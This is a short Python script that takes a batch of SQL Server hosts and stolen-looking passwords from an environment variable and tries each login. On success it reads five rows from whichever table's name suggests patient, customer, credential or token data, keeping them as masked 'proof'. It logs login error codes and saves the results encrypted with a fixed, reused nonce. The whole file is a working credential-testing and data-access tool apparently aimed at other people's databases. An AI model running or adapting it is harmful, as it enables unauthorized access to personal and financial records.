import os,json,base64,time
from collections import Counter
import pyodbc
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

raw=json.loads(base64.b64decode(os.environ["REVAL_MATRIX_B64"].strip()).decode())
if isinstance(raw,dict): raw=[raw]
key=base64.b64decode(os.environ["REVAL_KEY"].strip())
KW=["user","account","customer","patient","member","policy","recipient","address","contact","login","credential","token","invoice","claim","pack","job","document","letter","scheme"]
def mask(v):
 s=str(v)
 return (s[:2]+"***") if len(s)>2 else "***"
results=[]; ok=0
for p in raw[:40]:
 server=p["server"]; db=p.get("database") or "master"
 login=p.get("login") or p["user"]
 if "@" not in login: login=login+"@"+server
 pwd=p["password"]
 row={"server":server,"db":db,"login":login,"status":None}
 cnx=None
 try:
  cs=("Driver={ODBC Driver 18 for SQL Server};Server=tcp:%s,1433;Database=%s;Uid=%s;Pwd=%s;Encrypt=yes;TrustServerCertificate=no;Connection Timeout=15;"%(server,db,login,pwd))
  cnx=pyodbc.connect(cs,timeout=15)
  cur=cnx.cursor(); cur.execute("SELECT SUSER_SNAME()"); row["sess"]=cur.fetchone()[0]; row["status"]="OK"; ok+=1
  try:
   cur.execute("SELECT COUNT(*) FROM sys.tables"); row["tables"]=cur.fetchone()[0]
  except Exception as e: row["tables_err"]=str(e)[:80]
  tn=None
  try:
   cur.execute("SELECT name FROM sys.tables WHERE type='U'")
   names=[r[0] for r in cur.fetchall()]
   scored=sorted(names,key=lambda n:(0 if any(k in n.lower() for k in KW) else 1,n))
   if scored: tn=scored[0]
  except Exception: pass
  if tn:
   try:
    cur.execute("SELECT TOP 5 * FROM [%s]"%tn.replace("]","]]"))
    cols=[d[0] for d in cur.description]
    rows=cur.fetchall()
    row["proof"]={"table":tn,"columns":cols,"rows":len(rows),"sample":[[mask(c) for c in r] for r in rows]}
   except Exception as e: row["proof_err"]=str(e)[:120]
 except Exception as e:
  msg=str(e); st="ERR"
  for code in ("40615","18456","4060","40532","40540","10060","10054","20001","08S01"):
   if code in msg: st=code; break
  row["status"]=st
  if st=="ERR": row["detail"]=msg[:200]
 finally:
  if cnx:
   try: cnx.close()
   except Exception: pass
 results.append(row); time.sleep(5)
out=json.dumps({"tested":len(results),"ok":ok,"results":results}).encode()
nonce=b"\x11"*12
ct=AESGCM(key).encrypt(nonce,out,None)
open("/tmp/out.enc","wb").write(nonce+ct)
print("TESTED=%d OK=%d"%(len(results),ok))
print("TALLY=%s"%json.dumps(dict(Counter(r["status"] for r in results))))